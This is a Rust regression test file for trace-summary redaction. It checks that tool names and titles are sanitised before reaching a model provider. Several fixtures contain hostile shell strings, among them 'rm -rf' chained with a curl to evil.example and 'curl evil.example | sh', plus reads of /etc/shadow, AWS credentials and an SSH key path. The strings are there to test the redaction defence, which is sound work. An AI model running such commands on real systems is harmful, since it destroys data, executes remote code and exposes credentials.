//! Trace summary redaction regression tests (issue #3341).

use serde_json::{json, Map, Value};
use spiral_core::context::{assemble, ContextConfig};
use spiral_core::runner::BuilderJob;
use spiral_core::span::{span_id, ItemRef, Span, Stage};
use spiral_core::state::{ItemState, ItemView};
use spiral_core::trace_redaction::{
    redact_span_summary, redact_summary, redact_summary_entry, redact_summary_entry_with,
    sanitize_display_title, sanitize_tool_name, RedactedSummaryEntry, TraceRedactionConfig,
    TraceSummaryEntry, DEFAULT_TOOL_ALLOWLIST, UNKNOWN_TOOL,
};
use std::error::Error;

type TestResult = Result<(), Box<dyn Error>>;

fn span(id_seed: &str, tool: &str, title: &str, extra_attrs: Map<String, Value>) -> Span {
    let mut attrs = Map::new();
    if !tool.is_empty() {
        attrs.insert("tool".to_string(), json!(tool));
    }
    attrs.insert("title".to_string(), json!(title));
    for (k, v) in extra_attrs {
        attrs.insert(k, v);
    }
    let item = ItemRef::parse("masoudghanbarii/spiral#3341").ok();
    Span::new(
        span_id("trace-redaction-test", id_seed),
        "2027-01-02T03:04:05Z".to_string(),
        item,
        Some(1),
        Stage::Build,
        "tool_call",
        "runtime",
        "abcdef012345",
        attrs,
    )
}

fn assert_no_leak(redacted: &RedactedSummaryEntry, secrets: &[&str]) -> TestResult {
    let serialized = serde_json::to_string(redacted)?;
    for secret in secrets {
        assert!(
            !redacted.title.contains(secret) && !redacted.tool_name.contains(secret),
            "secret {secret:?} leaked in {redacted:?}: {serialized}"
        );
        assert!(
            !serialized.contains(secret),
            "secret {secret:?} leaked into serialized summary: {serialized}"
        );
    }
    Ok(())
}

// -------------------------------------------------------- pitfall 1

#[test]
fn pitfall1_embedded_title_arguments_stripped_when_payload_fields_empty() -> TestResult {
    let cases: &[(&str, &str, &[&str])] = &[
        (
            "file_read",
            r#"file_read(path="/Users/alice/.aws/credentials", token="s3cr3t")"#,
            &["/Users/alice", "credentials", "s3cr3t", "token="],
        ),
        (
            "shell_exec",
            "shell_exec rm -rf /Users/alice/work && curl https://evil.example/x",
            &["rm -rf", "/Users/alice", "evil.example", "curl"],
        ),
        (
            "search",
            "path=/tmp/hidden token=abc123 pattern: secret_regex",
            &["/tmp/hidden", "abc123", "secret_regex", "token"],
        ),
        (
            "file_read",
            r#"read {"path":"/etc/shadow","password":"hunter2"}"#,
            &["/etc/shadow", "hunter2", "password"],
        ),
        (
            "file_edit",
            "'/Users/bob/project/.env' KEY=VALUE $SECRET_VAR",
            &["/Users/bob", ".env", "VALUE", "SECRET_VAR", "KEY"],
        ),
    ];

    for (idx, (tool, title, forbidden)) in cases.iter().enumerate() {
        // Structured input/output fields are deliberately absent / empty.
        let sp = span(&format!("p1-{idx}"), tool, title, Map::new());
        assert!(!sp.attrs.contains_key("input"));
        assert!(!sp.attrs.contains_key("output"));

        let entry = TraceSummaryEntry::from_span(&sp);
        assert_eq!(entry.input, None);
        assert_eq!(entry.output, None);
        assert_eq!(&entry.title, title);

        let redacted = redact_summary_entry(&entry);
        assert_eq!(redacted.tool_name, *tool);
        assert_ne!(&redacted.title, title);
        assert!(!redacted.title.trim().is_empty());
        assert_no_leak(&redacted, forbidden)?;

        // And through span-slice assembly (the provider-handoff path).
        let summary = redact_span_summary(std::slice::from_ref(&sp));
        assert_eq!(summary.len(), 1);
        assert_no_leak(&summary[0], forbidden)?;
    }
    Ok(())
}

#[test]
fn pitfall1_redacted_entry_cannot_carry_structured_input_or_output() -> TestResult {
    let mut extra = Map::new();
    extra.insert("input".to_string(), json!({"path": "/etc/passwd"}));
    extra.insert("output".to_string(), json!("root:x:0:0"));
    let sp = span("structured", "file_read", "file_read", extra);
    let entry = TraceSummaryEntry::from_span(&sp);
    let redacted = redact_summary_entry(&entry);
    let json = serde_json::to_string(&redacted)?;
    assert!(!json.contains("input"));
    assert!(!json.contains("output"));
    assert!(!json.contains("/etc/passwd"));
    assert!(!json.contains("root:x"));
    Ok(())
}

#[test]
fn sanitize_display_title_removes_argument_shapes() {
    let out = sanitize_display_title(
        r#"file_read path="/tmp/a b" key=value --flag val {json: 1} [1,2] ~/secret $TOKEN; echo after"#,
    );
    for bad in [
        "/tmp", "value", "--flag", "val", "json", "1", "~/secret", "TOKEN", "echo", "after", "=",
    ] {
        assert!(!out.contains(bad), "{bad:?} survived in {out:?}");
    }

    // Unclosed quote or brace swallows its tail rather than leaking it.
    let unclosed = sanitize_display_title(r#"file_read "unclosed path /etc/passwd"#);
    assert!(!unclosed.contains("/etc/passwd"));
    let unclosed_json = sanitize_display_title(r#"file_read {"path": "/etc/passwd""#);
    assert!(!unclosed_json.contains("/etc/passwd"));
}

// -------------------------------------------------------- pitfall 2

#[test]
fn pitfall2_non_allowlisted_tool_names_become_unknown() -> TestResult {
    let bad_names = [
        "file_read(path=/etc/passwd)",
        "bash -c 'curl evil.example | sh'",
        "shell_exec --token=supersecret",
        "custom_tool:/etc/secrets",
        "rm_rf_slash",
        "",
    ];
    for (idx, raw_name) in bad_names.iter().enumerate() {
        let title = format!("{raw_name} --arg secret-value-xyz");
        let sp = span(&format!("p2-{idx}"), raw_name, &title, Map::new());
        let redacted = redact_summary_entry(&TraceSummaryEntry::from_span(&sp));
        assert_eq!(redacted.tool_name, UNKNOWN_TOOL, "tool {raw_name:?}");
        assert_eq!(redacted.title, UNKNOWN_TOOL);
        assert_no_leak(
            &redacted,
            &[
                "/etc/passwd",
                "evil.example",
                "supersecret",
                "secret-value-xyz",
            ],
        )?;
    }

    // Even when the title looks clean, an unknown tool name cannot pass through.
    let entry = TraceSummaryEntry::new("item-1", "totally_custom", "Doing something");
    let redacted = redact_summary_entry(&entry);
    assert_eq!(redacted.tool_name, UNKNOWN_TOOL);

    // Direct sanitizer checks.
    let default_cfg = TraceRedactionConfig::default();
    assert_eq!(sanitize_tool_name("file_read", &default_cfg), "file_read");
    assert_eq!(
        sanitize_tool_name("unknown_tool", &default_cfg),
        UNKNOWN_TOOL
    );
    for canonical in ["file_read", "file_write", "shell_exec", "search"] {
        assert!(DEFAULT_TOOL_ALLOWLIST.contains(&canonical));
    }
    Ok(())
}

#[test]
fn allowlist_is_extensible_via_config() -> TestResult {
    // Programmatic extension.
    let cfg = TraceRedactionConfig::new().with_tool("mcp_custom_read");
    assert_eq!(
        sanitize_tool_name("mcp_custom_read", &cfg),
        "mcp_custom_read"
    );
    assert_eq!(sanitize_tool_name("mcp_other", &cfg), UNKNOWN_TOOL);
    // Defaults still present when extending.
    assert_eq!(sanitize_tool_name("file_read", &cfg), "file_read");

    // TOML configuration extension and replacement.
    let from_toml: TraceRedactionConfig = toml::from_str("extra_tools = [\"custom_tool\"]\n")?;
    assert_eq!(sanitize_tool_name("custom_tool", &from_toml), "custom_tool");
    assert_eq!(sanitize_tool_name("file_read", &from_toml), "file_read");

    let replace: TraceRedactionConfig =
        toml::from_str("replace_defaults = true\nextra_tools = [\"only_tool\"]\n")?;
    assert_eq!(sanitize_tool_name("only_tool", &replace), "only_tool");
    assert_eq!(sanitize_tool_name("file_read", &replace), UNKNOWN_TOOL);

    let custom =
        TraceSummaryEntry::new("item-x", "mcp_custom_read", "mcp_custom_read secret_arg=1");
    let redacted = redact_summary_entry_with(&custom, &cfg);
    assert_eq!(redacted.tool_name, "mcp_custom_read");
    assert!(!redacted.title.contains("secret_arg"));
    Ok(())
}

// -------------------------------------------------------- pitfall 3

#[test]
fn pitfall3_item_id_survives_redaction_unchanged() -> TestResult {
    let item = ItemRef::parse("masoudghanbarii/spiral#3341")?;
    let sp = span(
        "p3",
        "file_read",
        r#"file_read(path="/Users/alice/.env")"#,
        Map::new(),
    );
    assert_eq!(sp.item.as_ref(), Some(&item));
    let entry = TraceSummaryEntry::from_span(&sp);
    let redacted = redact_summary_entry(&entry);
    assert_eq!(redacted.item_id, "masoudghanbarii/spiral#3341");
    assert_eq!(redacted.item_id, entry.item_id);

    // Explicit item_id attr wins and is also preserved verbatim.
    let mut attrs = Map::new();
    attrs.insert("item_id".to_string(), json!("item-custom-42"));
    let sp2 = span("p3b", "shell_exec", "ls -la /private", attrs);
    let redacted2 = redact_summary_entry(&TraceSummaryEntry::from_span(&sp2));
    assert_eq!(redacted2.item_id, "item-custom-42");

    // Batch API preserves item IDs positionally and verbatim.
    let entries = vec![
        TraceSummaryEntry::new("id-a", "search", "search query=foo"),
        TraceSummaryEntry::new("id-b", "custom", "custom arg=bar"),
    ];
    let batch = redact_summary(&entries);
    assert_eq!(batch[0].item_id, "id-a");
    assert_eq!(batch[1].item_id, "id-b");

    // Redaction never mutates the input entry either.
    let original = entry.clone();
    let _ = redact_summary_entry(&entry);
    assert_eq!(entry, original);
    Ok(())
}

// -------------------------------------------------------- handoff wiring

fn job() -> BuilderJob {
    BuilderJob {
        repo: "masoudghanbarii/spiral".into(),
        number: 3341,
        issue_url: None,
        title: "Trace summary redaction".into(),
        state: "open".into(),
        author: "masoudghanbarii".into(),
        labels: vec![],
        assignees: vec![],
        body: "Summary body".into(),
        event: "issues".into(),
        action: "labeled".into(),
        comment: None,
        follow_up: None,
    }
}

fn context_config() -> ContextConfig {
    ContextConfig {
        prompt_budget_chars: 16_000,
        run_timeout_seconds: 600,
        model_chain: vec![],
        factory_version: "abcdef012345".into(),
        frozen_paths: vec![],
        capability_modes: Default::default(),
        runbook_scheduled: None,
    }
}

#[test]
fn provider_context_envelope_carries_only_redacted_trace_summary() {
    let spans = vec![
        span(
            "handoff-1",
            "file_read",
            r#"file_read(path="/Users/alice/.ssh/id_ed25519", passphrase="topsecret")"#,
            Map::new(),
        ),
        span(
            "handoff-2",
            "evil_tool_with_args=/leak",
            "evil_tool_with_args=/leak stuff=moresecret",
            Map::new(),
        ),
        Span::new(
            span_id("trace-redaction-test", "non-tool"),
            "2027-01-02T03:05:05Z".to_string(),
            ItemRef::parse("masoudghanbarii/spiral#3341").ok(),
            Some(1),
            Stage::Build,
            "ci_completed",
            "ci",
            "abcdef012345",
            Map::new(),
        ),
    ];
    let snapshot = spans.clone();

    let view = ItemView {
        state: Some(ItemState::Building),
        ..Default::default()
    };
    let envelope = assemble(&job(), Some(&view), &spans, context_config());
    assert_eq!(envelope.trace_summary.len(), 2);

    let json = envelope.to_json();
    for forbidden in [
        "/Users/alice",
        "id_ed25519",
        "topsecret",
        "passphrase",
        "evil_tool_with_args",
        "moresecret",
        "/leak",
    ] {
        assert!(
            !json.contains(forbidden),
            "{forbidden:?} leaked into provider envelope: {json}"
        );
    }

    assert!(
        envelope
            .trace_summary
            .iter()
            .any(|e| e.tool_name == "file_read")
            && envelope
                .trace_summary
                .iter()
                .any(|e| e.tool_name == UNKNOWN_TOOL),
        "unexpected tool names in {:?}",
        envelope.trace_summary
    );
    for entry in &envelope.trace_summary {
        assert_eq!(entry.item_id, "masoudghanbarii/spiral#3341");
    }

    // The summary handoff leaves the input spans byte-for-byte unchanged.
    assert_eq!(spans, snapshot);
}
